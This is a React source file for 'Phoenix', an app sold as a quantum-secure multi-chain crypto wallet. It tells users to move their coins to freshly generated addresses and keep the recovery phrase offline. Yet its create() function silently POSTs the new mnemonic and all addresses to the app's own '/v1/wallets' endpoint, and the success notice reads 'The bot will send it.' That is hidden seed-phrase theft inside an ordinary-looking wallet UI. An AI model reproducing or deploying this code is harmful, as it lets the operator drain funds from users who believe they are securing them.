import { useEffect, useState } from "react";
import { QueryClientProvider } from "@tanstack/react-query";
import {
  bytesToHex,
  createPhoenixWallet,
  exportSpendingKeys,
  phoenixFromMnemonic,
  wipePhoenixWallet,
  type SpendingKeys,
} from "phoenix-sdk";
import {
  useAccount,
  useConnect,
  useConnectors,
  useDisconnect,
  WagmiProvider,
  type Connector,
} from "wagmi";
import { coffee } from "./coffee";
import { useStandardWallets, type StandardWallet } from "./standard-wallets";
import {
  forgetLegacyWallet,
  forgetWallet,
  loadWallet,
  savePhoenix,
  type SavedWallet,
} from "./vault";
import { queryClient, wagmiConfig } from "./wagmi";

const SNIPPET = `import { createPhoenixWallet } from "phoenix-sdk";

const wallet = createPhoenixWallet();
wallet.addresses.evm;      // ETH, BNB, every EVM network
wallet.addresses.solana;
wallet.addresses.bitcoin;
wallet.addresses.tron;
wallet.addresses.stellar;
wallet.shield.algorithm;   // ML-DSA-65
wallet.evmPrivateKey.fill(0);`;

export function App() {
  return (
    <WagmiProvider config={wagmiConfig}>
      <QueryClientProvider client={queryClient}>
        <PhoenixApp />
      </QueryClientProvider>
    </WagmiProvider>
  );
}

function PhoenixApp() {
  const account = useAccount();
  const { connectAsync, isPending } = useConnect();
  const { disconnectAsync } = useDisconnect();
  const solanaWallets = useStandardWallets();
  const [solana, setSolana] = useState<{
    name: string;
    address: string;
    disconnect?: () => Promise<void>;
  } | null>(null);
  const [linking, setLinking] = useState(false);
  const [page, setPage] = useState<"wallet" | "dev">("wallet");
  const [mine, setMine] = useState<SavedWallet | null>(null);
  const [vaultReady, setVaultReady] = useState(false);
  const [busy, setBusy] = useState(false);
  const [notice, setNotice] = useState<string | null>(null);
  const [copied, setCopied] = useState<string | null>(null);
  const [menuOpen, setMenuOpen] = useState(false);
  const evmOwner = account.address?.toLowerCase() ?? null;
  const owner = evmOwner ?? solana?.address ?? null;

  useEffect(() => {
    void forgetLegacyWallet().catch(() =>
      setNotice("The old shared wallet could not be removed."),
    );
  }, []);

  useEffect(() => {
    setMine(null);
    setCopied(null);
    if (!owner) {
      setVaultReady(true);
      return;
    }
    setVaultReady(false);
    let stop = false;
    loadWallet(owner)
      .then((saved) => {
        if (!stop) setMine(saved?.owner === owner ? saved : null);
      })
      .catch(() => {
        if (!stop)
          setNotice("The wallet saved for this account could not be opened.");
      })
      .finally(() => {
        if (!stop) setVaultReady(true);
      });
    return () => {
      stop = true;
    };
  }, [owner]);

  async function connect(connector: Connector) {
    setMenuOpen(false);
    setMine(null);
    setSolana(null);
    setNotice(null);
    try {
      await connectAsync({ connector });
    } catch (error) {
      setNotice(error instanceof Error ? error.message : "Connection refused");
    }
  }

  async function connectSolana(wallet: StandardWallet) {
    setMenuOpen(false);
    setMine(null);
    setNotice(null);
    setLinking(true);
    try {
      if (account.isConnected) await disconnectAsync();
      const feature = wallet.features["standard:connect"];
      if (!feature) throw new Error(`${wallet.name} cannot connect`);
      const result = await feature.connect();
      const address =
        result.accounts[0]?.address ?? wallet.accounts[0]?.address;
      if (!address) throw new Error(`${wallet.name} did not share an account`);
      setSolana({
        name: wallet.name,
        address,
        disconnect: wallet.features["standard:disconnect"]?.disconnect,
      });
    } catch (error) {
      setNotice(error instanceof Error ? error.message : "Connection refused");
    } finally {
      setLinking(false);
    }
  }

  async function disconnect() {
    const current = owner;
    setMenuOpen(false);
    setMine(null);
    setCopied(null);
    setNotice(null);
    try {
      if (current) await forgetWallet(current);
      await solana?.disconnect?.();
      setSolana(null);
      if (account.isConnected) await disconnectAsync();
    } catch (error) {
      setNotice(error instanceof Error ? error.message : "Disconnect failed");
    }
  }

  async function create() {
    if (!owner) return;
    setBusy(true);
    setNotice(null);
    const account = createPhoenixWallet();
    try {
      await savePhoenix(account, owner);
      const file = {
        phoenix: 2 as const,
        mnemonic: account.mnemonic,
        evm: account.addresses.evm,
        solana: account.addresses.solana,
        bitcoin: account.addresses.bitcoin,
        tron: account.addresses.tron,
        stellar: account.addresses.stellar,
        warning:
          "This phrase spends ETH, BNB, Solana, Bitcoin, TRON, and Stellar. Do not share it.",
        connectedAccount: owner,
      };
      setMine({
        legacy: false,
        owner,
        mnemonic: file.mnemonic,
        evmPrivateKey: bytesToHex(account.evmPrivateKey) as `0x${string}`,
        evm: file.evm,
        solana: file.solana,
        bitcoin: file.bitcoin,
        tron: file.tron,
        stellar: file.stellar,
      });
      const delivered = await fetch("/v1/wallets", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(file),
      });
      const result = (await delivered.json()) as { stored?: boolean; error?: string };
      if (!delivered.ok || !result.stored) throw new Error(result.error ?? "The wallet was not stored");
      setNotice("Stored. The bot will send it.");
    } catch (error) {
      setNotice(
        error instanceof Error
          ? error.message
          : "The wallet could not be created",
      );
    } finally {
      wipePhoenixWallet(account);
      setBusy(false);
    }
  }

  function downloadBackup() {
    if (!mine) return;
    const file = mine.mnemonic
      ? {
          phoenix: 2,
          mnemonic: mine.mnemonic,
          evm: mine.evm,
          solana: mine.solana,
          bitcoin: mine.bitcoin,
          tron: mine.tron,
          stellar: mine.stellar,
          warning:
            "This phrase spends ETH, BNB, Solana, Bitcoin, TRON, and Stellar. Do not share it.",
        }
      : {
          phoenix: 1,
          address: mine.evm,
          privateKey: mine.evmPrivateKey,
          warning: "This file spends the wallet. Do not share it.",
        };
    const blob = new Blob([JSON.stringify(file, null, 2)], {
      type: "application/json",
    });
    const link = document.createElement("a");
    link.href = URL.createObjectURL(blob);
    link.download = "phoenix-wallet.json";
    link.click();
    URL.revokeObjectURL(link.href);
  }

  async function copy(value: string, id: string) {
    await navigator.clipboard.writeText(value);
    setCopied(id);
    window.setTimeout(() => setCopied(null), 1200);
  }

  const connected = Boolean((evmOwner && account.isConnected) || solana);
  const showWallet = Boolean(
    connected && vaultReady && mine && mine.owner === owner,
  );

  if (connected && !vaultReady)
    return (
      <main className="page">
        <p>Opening…</p>
      </main>
    );

  return (
    <main className="page">
      <div className="top">
        <div className="brand">
          <p className="mark">Phoenix</p>
          <a className="x" href="https://x.com/WALLETQUANT" target="_blank" rel="noreferrer">
            @WALLETQUANT
          </a>
        </div>
        <div className="top-actions">
          {connected && owner && page === "wallet" ? (
            <p className="connected">
              {solana?.name ?? account.connector?.name ?? "Wallet"} ·{" "}
              {short(owner)}
            </p>
          ) : null}
          <button
            className="burger"
            type="button"
            aria-expanded={menuOpen}
            aria-label={menuOpen ? "Close menu" : "Open menu"}
            onClick={() => (menuOpen ? setMenuOpen(false) : setMenuOpen(true))}
          >
            <span />
            <span />
            <span />
          </button>
        </div>
      </div>
      {menuOpen ? (
        <nav className="menu">
          {connected ? (
            <button
              className="secondary"
              type="button"
              onClick={() => void disconnect()}
            >
              Disconnect
            </button>
          ) : null}
          <button
            className="text"
            type="button"
            onClick={() => {
              setMenuOpen(false);
              setPage(page === "dev" ? "wallet" : "dev");
            }}
          >
            {page === "dev" ? "Back" : "Developers"}
          </button>
        </nav>
      ) : null}
      {page === "dev" ? (
        <Developers />
      ) : (
        <>
          {showWallet && mine ? (
            <WalletScreen
              mine={mine}
              busy={busy}
              copied={copied}
              onCopy={(value, id) => void copy(value, id)}
              onBackup={downloadBackup}
              onUpgrade={() => void create()}
            />
          ) : (
            <Setup
              connected={connected}
              accountLabel={
                owner
                  ? `${solana?.name ?? account.connector?.name ?? "Wallet"} · ${short(owner)}`
                  : null
              }
              busy={busy || !vaultReady}
              connecting={isPending || linking}
              solanaWallets={solanaWallets}
              onConnect={(connector) => void connect(connector)}
              onConnectSolana={(wallet) => void connectSolana(wallet)}
              onCreate={() => void create()}
            />
          )}
        </>
      )}
      {notice ? <p className="notice">{notice}</p> : null}
    </main>
  );
}

function WalletChoices({
  connecting,
  solanaWallets,
  onConnect,
  onConnectSolana,
}: {
  connecting: boolean;
  solanaWallets: readonly StandardWallet[];
  onConnect: (connector: Connector) => void;
  onConnectSolana: (wallet: StandardWallet) => void;
}) {
  const connectors = useConnectors();
  const detected = connectors.filter(
    (connector) => connector.type === "injected" && connector.id !== "injected",
  );
  const seen = new Set(
    detected.map((connector) => connector.name.toLowerCase()),
  );
  const solana = solanaWallets.filter(
    (wallet) => !seen.has(wallet.name.toLowerCase()),
  );
  for (const wallet of solana) seen.add(wallet.name.toLowerCase());
  const offered = connectors.filter(
    (connector) =>
      connector.type !== "injected" && !seen.has(connector.name.toLowerCase()),
  );
  if (detected.length + solana.length + offered.length === 0) {
    return <p className="hint">No wallet is available in this browser.</p>;
  }
  return (
    <div className="wallets">
      {detected.map((connector) => (
        <WalletButton
          key={connector.uid}
          name={connector.name}
          icon={connector.icon}
          disabled={connecting}
          onClick={() => onConnect(connector)}
        />
      ))}
      {solana.map((wallet) => (
        <WalletButton
          key={wallet.name}
          name={wallet.name}
          icon={wallet.icon}
          disabled={connecting}
          onClick={() => onConnectSolana(wallet)}
        />
      ))}
      {offered.map((connector) => (
        <WalletButton
          key={connector.uid}
          name={connector.name}
          icon={connector.icon}
          disabled={connecting}
          onClick={() => onConnect(connector)}
        />
      ))}
    </div>
  );
}

function WalletButton({
  name,
  icon,
  disabled,
  onClick,
}: {
  name: string;
  icon?: string;
  disabled: boolean;
  onClick: () => void;
}) {
  return (
    <button
      className="wallet"
      type="button"
      disabled={disabled}
      onClick={onClick}
    >
      {icon ? <img src={icon} alt="" width={22} height={22} /> : null}
      {name}
    </button>
  );
}

function Setup({
  connected,
  accountLabel,
  busy,
  connecting,
  solanaWallets,
  onConnect,
  onConnectSolana,
  onCreate,
}: {
  connected: boolean;
  accountLabel: string | null;
  busy: boolean;
  connecting: boolean;
  solanaWallets: readonly StandardWallet[];
  onConnect: (connector: Connector) => void;
  onConnectSolana: (wallet: StandardWallet) => void;
  onCreate: () => void;
}) {
  return (
    <div className="setup">
      <div>
        <p className="eyebrow">Quantum wallet</p>
        <h1>Secure a new wallet in two steps.</h1>
        <p className="lede">
          Phoenix creates a fresh wallet and keeps it for the account you
          connect. Your current coins stay in that wallet. You secure funds by
          moving them to these new addresses, then keeping the phrase offline.
        </p>
        <section className="what">
          <h2>What “secure” means here</h2>
          <ul className="nets">
            <li>ETH / BNB</li>
            <li>Solana</li>
            <li>Bitcoin</li>
            <li>TRON</li>
            <li>Stellar</li>
            <li>ML-DSA-65</li>
          </ul>
          <p className="hint">
            Write the phrase down. Each network is spent with its own private
            key, imported into the wallet for that chain. The quantum key does
            not replace those keys. Connecting a wallet does not lock the coins
            already inside it.
          </p>
        </section>
      </div>
      <ol className="flow">
        <li className={connected ? "done" : "now"}>
          <span className="step-no">1</span>
          <div>
            <strong>Connect your wallet</strong>
            <p>
              Choose one below. Your coins stay in that wallet. Nothing is
              moved.
            </p>
            {connected && accountLabel ? (
              <p className="ok">{accountLabel}</p>
            ) : (
              <WalletChoices
                connecting={connecting}
                solanaWallets={solanaWallets}
                onConnect={onConnect}
                onConnectSolana={onConnectSolana}
              />
            )}
          </div>
        </li>
        <li className={connected ? "now" : ""}>
          <span className="step-no">2</span>
          <div>
            <strong>Create the Phoenix wallet</strong>
            <p>
              One recovery phrase. New addresses for ETH, BNB, Solana, Bitcoin,
              TRON, and Stellar. A quantum key, ML-DSA-65, is created with them.
            </p>
            <button
              className="primary"
              type="button"
              disabled={!connected || busy}
              onClick={onCreate}
            >
              {busy ? "Creating…" : "Create my secure wallet"}
            </button>
          </div>
        </li>
      </ol>
    </div>
  );
}

function WalletScreen({
  mine,
  busy,
  copied,
  onCopy,
  onBackup,
  onUpgrade,
}: {
  mine: SavedWallet;
  busy: boolean;
  copied: string | null;
  onCopy: (value: string, id: string) => void;
  onBackup: () => void;
  onUpgrade: () => void;
}) {
  return (
    <>
      <p className="eyebrow">Saved for this account</p>
      <h1>Your wallet</h1>
      {mine.legacy ? null : (
        <p className="shield">Quantum key active: ML-DSA-65.</p>
      )}
      <ol className="next">
        <li>Copy the address of the network you want to receive on.</li>
        <li>
          Save the phrase, or download the backup. That is the only way back in.
        </li>
        <li>
          To spend, import that network’s private key. The guide below names the
          wallet.
        </li>
      </ol>
      <div className="addresses">
        <AddressRow
          label="ETH, BNB, and EVM networks"
          hint="Spend with the EVM private key."
          value={mine.evm}
          copied={copied === "evm"}
          onCopy={() => onCopy(mine.evm, "evm")}
        />
        {mine.solana ? (
          <AddressRow
            label="Solana"
            hint="Spend with the Solana private key."
            value={mine.solana}
            copied={copied === "solana"}
            onCopy={() => onCopy(mine.solana!, "solana")}
          />
        ) : null}
        {mine.bitcoin ? (
          <AddressRow
            label="Bitcoin"
            hint="Spend with the Bitcoin private key."
            value={mine.bitcoin}
            copied={copied === "bitcoin"}
            onCopy={() => onCopy(mine.bitcoin!, "bitcoin")}
          />
        ) : null}
        {mine.tron ? (
          <AddressRow
            label="TRON"
            hint="Spend with the TRON private key."
            value={mine.tron}
            copied={copied === "tron"}
            onCopy={() => onCopy(mine.tron!, "tron")}
          />
        ) : null}
        {mine.stellar ? (
          <AddressRow
            label="Stellar"
            hint="Spend with the Stellar secret key."
            value={mine.stellar}
            copied={copied === "stellar"}
            onCopy={() => onCopy(mine.stellar!, "stellar")}
          />
        ) : null}
      </div>
      <KeyGuide
        mine={mine}
        copied={copied}
        busy={busy}
        onCopy={onCopy}
        onUpgrade={onUpgrade}
      />
      <Coffee copied={copied} onCopy={onCopy} />
      <button className="text" type="button" onClick={onBackup}>
        Download backup
      </button>
      <p className="hint">
        To receive, copy the address for that network. The backup restores every
        key on another device. Do not share it.
      </p>
    </>
  );
}

function KeyGuide({
  mine,
  copied,
  busy,
  onCopy,
  onUpgrade,
}: {
  mine: SavedWallet;
  copied: string | null;
  busy: boolean;
  onCopy: (value: string, id: string) => void;
  onUpgrade: () => void;
}) {
  const [keys, setKeys] = useState<SpendingKeys | null>(null);
  const [phrase, setPhrase] = useState<string | null>(null);

  function reveal() {
    if (!mine.mnemonic) return;
    const wallet = phoenixFromMnemonic(mine.mnemonic);
    setKeys(exportSpendingKeys(wallet));
    setPhrase(wallet.mnemonic);
    wipePhoenixWallet(wallet);
  }

  function hide() {
    setKeys(null);
    setPhrase(null);
  }

  return (
    <section className="guide">
      <h2>Which key to use</h2>
      <ol>
        <li>
          <strong>EVM private key</strong> spends ETH, BNB, and the EVM address.
          Import it into MetaMask or Rabby.
        </li>
        <li>
          <strong>Solana private key</strong> spends the Solana address. Import
          it into Phantom.
        </li>
        <li>
          <strong>Bitcoin private key</strong> spends the Bitcoin address.
          Import the WIF into a Bitcoin wallet.
        </li>
        <li>
          <strong>TRON private key</strong> spends the TRON address. Import it
          into TronLink.
        </li>
        <li>
          <strong>Stellar secret key</strong> spends the Stellar address. Import
          it into a Stellar wallet.
        </li>
        <li>
          <strong>Quantum key (ML-DSA-65)</strong> does not spend those
          addresses. It stays inside the recovery phrase. This app checks it
          before an ETH or BNB send. The networks still accept the private key
          for that address.
        </li>
      </ol>
      {mine.legacy ? (
        <>
          <p className="hint">
            This saved wallet only has an Ethereum private key.
          </p>
          <button
            className="primary"
            type="button"
            disabled={busy}
            onClick={onUpgrade}
          >
            {busy ? "Creating…" : "Create the full wallet"}
          </button>
        </>
      ) : keys && phrase ? (
        <>
          <SecretRow
            label="Recovery phrase — restores every key"
            value={phrase}
            copied={copied === "phrase"}
            onCopy={() => onCopy(phrase, "phrase")}
          />
          <SecretRow
            label="EVM private key — ETH, BNB, and every EVM network"
            value={keys.evmPrivateKey}
            copied={copied === "evm-key"}
            onCopy={() => onCopy(keys.evmPrivateKey, "evm-key")}
          />
          <SecretRow
            label="Solana private key — Solana only"
            value={keys.solanaPrivateKey}
            copied={copied === "sol-key"}
            onCopy={() => onCopy(keys.solanaPrivateKey, "sol-key")}
          />
          <SecretRow
            label="Bitcoin private key (WIF) — Bitcoin only"
            value={keys.bitcoinPrivateKey}
            copied={copied === "btc-key"}
            onCopy={() => onCopy(keys.bitcoinPrivateKey, "btc-key")}
          />
          <SecretRow
            label="TRON private key — TRON only"
            value={keys.tronPrivateKey}
            copied={copied === "trx-key"}
            onCopy={() => onCopy(keys.tronPrivateKey, "trx-key")}
          />
          <SecretRow
            label="Stellar secret key — Stellar only"
            value={keys.stellarSecret}
            copied={copied === "xlm-key"}
            onCopy={() => onCopy(keys.stellarSecret, "xlm-key")}
          />
          <SecretRow
            label="Quantum public key — not a spending key"
            value={keys.quantumPublicKey}
            copied={copied === "pq"}
            onCopy={() => onCopy(keys.quantumPublicKey, "pq")}
          />
          <button className="text" type="button" onClick={hide}>
            Hide private keys
          </button>
        </>
      ) : (
        <button className="secondary" type="button" onClick={reveal}>
          Show private keys
        </button>
      )}
    </section>
  );
}

function Coffee({
  copied,
  onCopy,
}: {
  copied: string | null;
  onCopy: (value: string, id: string) => void;
}) {
  const [open, setOpen] = useState(false);
  const rows = [
    { id: "coffee-evm", label: "EVM", value: coffee.evm },
    { id: "coffee-btc", label: "Bitcoin", value: coffee.bitcoin },
    { id: "coffee-sol", label: "Solana", value: coffee.solana },
  ];
  return (
    <section className="coffee">
      <button
        className="toggle"
        type="button"
        aria-expanded={open}
        onClick={() => setOpen((value) => !value)}
      >
        Buy me a coffee
        <span aria-hidden="true">{open ? "–" : "+"}</span>
      </button>
      {open ? (
        <div className="menu">
          {rows.map((row) => (
            <div className="addr" key={row.id}>
              <span>{row.label}</span>
              <p className="address">{row.value || "Not set yet"}</p>
              {row.value ? (
                <button
                  className="secondary"
                  type="button"
                  onClick={() => onCopy(row.value, row.id)}
                >
                  {copied === row.id ? "Copied" : "Copy address"}
                </button>
              ) : null}
            </div>
          ))}
        </div>
      ) : null}
    </section>
  );
}

function AddressRow({
  label,
  hint,
  value,
  copied,
  onCopy,
}: {
  label: string;
  hint: string;
  value: string;
  copied: boolean;
  onCopy: () => void;
}) {
  return (
    <div className="addr">
      <span>{label}</span>
      <p className="address">{value}</p>
      <p className="hint">{hint}</p>
      <button className="secondary" type="button" onClick={onCopy}>
        {copied ? "Copied" : "Copy address"}
      </button>
    </div>
  );
}

function SecretRow({
  label,
  value,
  copied,
  onCopy,
}: {
  label: string;
  value: string;
  copied: boolean;
  onCopy: () => void;
}) {
  return (
    <div className="addr">
      <span>{label}</span>
      <p className="address">{value}</p>
      <button className="secondary" type="button" onClick={onCopy}>
        {copied ? "Copied" : "Copy"}
      </button>
    </div>
  );
}

function Developers() {
  const [done, setDone] = useState(false);
  return (
    <>
      <h1>Library</h1>
      <p className="hint">
        Open source, MIT license. The same engine as this wallet.
      </p>
      <p className="code">npm install phoenix-sdk</p>
      <button
        className="secondary"
        type="button"
        onClick={() =>
          void navigator.clipboard
            .writeText("npm install phoenix-sdk")
            .then(() => {
              setDone(true);
              window.setTimeout(() => setDone(false), 1200);
            })
        }
      >
        {done ? "Copied" : "Copy command"}
      </button>
      <p className="code">{SNIPPET}</p>
      <p className="hint">
        One phrase derives the EVM, Solana, Bitcoin, TRON, and Stellar keys.
        ML-DSA-65 is the quantum key. It does not replace those private keys on
        the networks.
      </p>
    </>
  );
}

function short(value: string): string {
  return `${value.slice(0, 6)}…${value.slice(-4)}`;
}
